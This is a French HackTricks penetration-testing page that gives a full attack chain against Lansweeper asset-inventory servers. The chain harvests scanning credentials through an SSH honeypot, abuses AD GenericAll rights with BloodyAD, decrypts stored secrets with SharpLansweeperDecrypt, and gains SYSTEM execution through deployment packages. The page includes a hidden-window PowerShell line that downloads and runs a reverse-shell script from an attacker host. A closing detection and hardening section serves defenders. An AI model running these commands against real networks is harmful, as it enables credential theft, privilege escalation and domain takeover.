# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Abus de Lansweeper : collecte d’identifiants, déchiffrement de secrets et exécution de code à distance via le déploiement

{{#include ../../banners/hacktricks-training.md}}

Lansweeper est une plateforme de découverte et d’inventaire des actifs informatiques, couramment déployée sous Windows et intégrée à Active Directory. Les identifiants configurés dans Lansweeper sont utilisés par ses moteurs d’analyse pour s’authentifier auprès des actifs via des protocoles tels que SSH, SMB/WMI et WinRM. Les erreurs de configuration permettent souvent :

- L’interception d’identifiants en redirigeant une cible d’analyse vers un hôte contrôlé par un attaquant (pot de miel)
- L’exploitation des ACL AD exposées par les groupes liés à Lansweeper afin d’obtenir un accès à distance
- Le déchiffrement sur l’hôte des secrets configurés dans Lansweeper (chaînes de connexion et identifiants d’analyse enregistrés)
- L’exécution de code sur les terminaux gérés via la fonctionnalité Deployment (souvent avec les privilèges SYSTEM)

Cette page résume des méthodes pratiques et des commandes permettant aux attaquants d’exploiter ces comportements lors d’opérations de sécurité.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Collecter des identifiants d’analyse via un pot de miel (exemple SSH)

Principe : créez une cible d’analyse pointant vers votre hôte et associez-y les identifiants d’analyse existants. Lorsque l’analyse s’exécute, Lansweeper tente de s’authentifier avec ces identifiants, que votre pot de miel pourra récupérer.<sup>[[1]](#references)</sup>

Aperçu des étapes (interface Web) :
- Analyse → Cibles d’analyse → Ajouter une cible d’analyse
  - Type : IP Range (ou Single IP) = votre adresse IP VPN
  - Configurez un port SSH accessible (par exemple, 2022 si le port 22 est bloqué)
  - Désactivez la planification et prévoyez de lancer l’analyse manuellement
- Scanning → Scanning Credentials → vérifiez que des identifiants Linux/SSH existent ; associez-les à la nouvelle cible (activez-les tous si nécessaire)
- Cliquez sur « Scan now » sur la cible
- Exécutez un pot de miel SSH et récupérez le nom d’utilisateur et le mot de passe utilisés lors de la tentative

Exemple avec sshesame :<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Validez les identifiants récupérés auprès des services du contrôleur de domaine :

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Remarques
- Les autres protocoles ne sont pas équivalents : un écouteur SMB/WinRM obtient généralement une réponse à un défi NTLM plutôt qu’un mot de passe en clair. La possibilité de la casser ou de la relayer dépend des protections négociées par le protocole ; voir [l’empoisonnement réseau et les attaques par relais](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). L’authentification SSH par mot de passe est généralement le cas le plus simple pour obtenir des identifiants en clair.
- L’authentification SSH par clé publique révèle au serveur le nom d’utilisateur et l’empreinte de la clé publique, **pas** la clé privée ni sa phrase secrète. Récupérez les identifiants associés à une clé depuis le serveur Lansweeper compromis, au lieu de vous attendre à ce qu’un pot de miel les divulgue.<sup>[[2]](#references)</sup>
- De nombreux scanners s’identifient avec des bannières client distinctives (par exemple, RebexSSH) et tentent des commandes inoffensives (uname, whoami, etc.).

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>L’ordre de sélection des identifiants est important

Lors d’une nouvelle analyse, Lansweeper réessaie d’abord les identifiants qui ont réussi en dernier pour cet actif, puis les identifiants explicitement associés, dans l’ordre configuré, et enfin les identifiants globaux du même type. Un honeypot qui accepte la première authentification par mot de passe ne verra donc normalement pas les identifiants de repli suivants ; lors d’une évaluation autorisée du chemin des identifiants, consignez et rejetez les tentatives si l’objectif est de vérifier la séquence complète de repli.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) Abus des ACL AD : obtenir un accès à distance en s’ajoutant à un groupe d’administrateurs d’application

Utilisez BloodHound pour énumérer les droits effectifs du compte compromis. On découvre souvent un groupe propre au scanner ou à l’application (par exemple, « Lansweeper Discovery ») disposant des droits GenericAll sur un groupe privilégié (par exemple, « Lansweeper Admins »). Si le groupe privilégié est également membre de « Remote Management Users », WinRM devient accessible dès que nous nous y ajoutons.<sup>[[1]](#references)[[5]](#references)</sup>

Exemples de collecte :

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

Exploitez GenericAll sur un groupe avec BloodyAD (Linux) :<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Obtenez ensuite un shell interactif :

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Conseil : les opérations Kerberos sont sensibles au facteur temps. Si vous rencontrez KRB_AP_ERR_SKEW, synchronisez d’abord l’heure avec le contrôleur de domaine :

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Déchiffrer les secrets configurés dans Lansweeper sur l’hôte

Sur le serveur Lansweeper, le site ASP.NET stocke généralement une chaîne de connexion chiffrée et une clé symétrique utilisée par l’application. Avec un accès local approprié, vous pouvez déchiffrer la chaîne de connexion à la base de données, puis extraire les identifiants d’analyse enregistrés.<sup>[[1]](#references)</sup>

Emplacements habituels :
- Configuration Web : `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Clé de l’application : `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Utilisez SharpLansweeperDecrypt pour automatiser le déchiffrement et l’extraction des identifiants enregistrés. Sans arguments, l’exécutable actuel déchiffre `web.config`, se connecte à la base de données et extrait tous les identifiants d’analyse configurés ; `-e` permet également le déchiffrement hors ligne ou manuel lorsqu’une valeur chiffrée et le fichier de clé sont déjà disponibles :<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

Le résultat attendu comprend les détails de connexion à la base de données et les identifiants d’analyse en clair, tels que les comptes Windows et Linux utilisés dans l’ensemble du parc. Ceux-ci disposent souvent de droits locaux élevés sur les hôtes du domaine :

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Utilisez les identifiants d’analyse Windows récupérés pour obtenir un accès privilégié :

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Déploiement Lansweeper → exécution de code à distance en tant que SYSTEM

En tant que membre de « Lansweeper Admins », l’interface Web donne accès aux sections Déploiement et Configuration. Sous Déploiement → Packages de déploiement, vous pouvez créer des packages qui exécutent des commandes arbitraires sur les actifs ciblés. Lansweeper utilise un identifiant d’analyse avec des privilèges d’administration pour accéder au Planificateur de tâches de la cible et à `C$`, puis crée une tâche pour le déploiement. Lorsque le package utilise le mode d’exécution **Compte système** , la charge utile s’exécute en tant que `NT AUTHORITY\SYSTEM` ; les autres modes d’exécution peuvent utiliser l’identifiant d’analyse associé ou l’utilisateur actuellement connecté, vérifiez donc le mode sélectionné au lieu de supposer qu’il s’agit de SYSTEM.<sup>[[1]](#references)[[7]](#references)</sup>

Étapes générales :
- Créez un package de déploiement qui exécute une commande PowerShell ou cmd sur une seule ligne (shell inversé, ajout d’un utilisateur, etc.).
- Ciblez l’actif souhaité (par exemple, le contrôleur de domaine ou l’hôte où Lansweeper est exécuté), puis cliquez sur Déployer/Exécuter maintenant.
- Récupérez votre shell avec les privilèges SYSTEM.

Exemples de charges utiles (PowerShell) :

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- Les actions de déploiement génèrent beaucoup d’activité et laissent des journaux dans Lansweeper et dans les journaux d’événements Windows. Utilisez-les avec discernement.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Artefacts de déploiement et second point d’exposition des identifiants

Le scanner écrit son exécutable de déploiement dans `C:\Windows\LSDeployment` via `C$`. Les fichiers de package sont normalement lus depuis `DefaultPackageShare$`, situé dans `C:\Program Files (x86)\Lansweeper\PackageShare`, ou depuis un partage de packages propre à une plage d’adresses IP. Point important : Lansweeper indique que l’identifiant du partage de packages est stocké sous forme **chiffrée de manière réversible dans le registre de chaque ordinateur recevant un déploiement**. Considérez tout terminal géré compromis comme un point de divulgation potentiel pour le compte associé à ce partage, et inspectez le répertoire de déploiement, l’historique du Planificateur de tâches et les partages de packages configurés lors de l’analyse des activités de Lansweeper.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Détection et renforcement de la sécurité

- Limitez ou supprimez les énumérations SMB anonymes. Surveillez les cycles RID et les accès anormaux aux partages Lansweeper.
- Contrôle du trafic sortant : bloquez ou limitez strictement les connexions SSH/SMB/WinRM sortantes depuis les hôtes de scan. Déclenchez des alertes en cas d’utilisation de ports non standard (par exemple, 2022) et de bannières client inhabituelles, comme Rebex.
- Protégez `Website\\web.config` et `Key\\Encryption.txt`. Stockez les secrets dans un coffre-fort et renouvelez-les en cas d’exposition. Envisagez des comptes de service dotés de privilèges minimaux et l’utilisation de gMSA lorsque cela est possible.
- Surveillance d’AD : déclenchez des alertes en cas de modification des groupes liés à Lansweeper (par exemple, « Lansweeper Admins » et « Remote Management Users ») et de modification des ACL accordant les droits GenericAll/Write sur des groupes privilégiés.
- Auditez la création, la modification et l’exécution des packages de déploiement, et mettez en corrélation les nouvelles tâches planifiées à distance avec les écritures dans `C:\Windows\LSDeployment` ; déclenchez des alertes pour les packages qui lancent `cmd.exe`/`powershell.exe` ou établissent des connexions sortantes inattendues.
- Accordez aux identifiants du partage de packages uniquement l’autorisation **Lecture et exécution** et ne les réutilisez jamais à des fins d’administration. Privilégiez un inventaire basé sur des agents lorsque cela est possible : si tous les ordinateurs sont analysés par un agent et que le module de déploiement n’est pas utilisé, Lansweeper n’a pas besoin d’identifiants d’analyse d’ordinateurs stockés.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>Sujets connexes
- [Énumération SMB/LSA/SAMR et balayage des RID](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Authentification Kerberos et considérations liées au décalage d’horloge](kerberos-authentication.md)
- [Analyse des chemins avec BloodHound](bloodhound.md)
- [Utilisation de WinRM et déplacement latéral](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Références
- [1] [HTB : Sweep — Exploiter l’analyse Lansweeper, les ACL AD et les secrets pour prendre le contrôle d’un contrôleur de domaine (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (pot de miel SSH)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Créer et mapper des identifiants d’analyse — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Conditions requises pour le déploiement — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
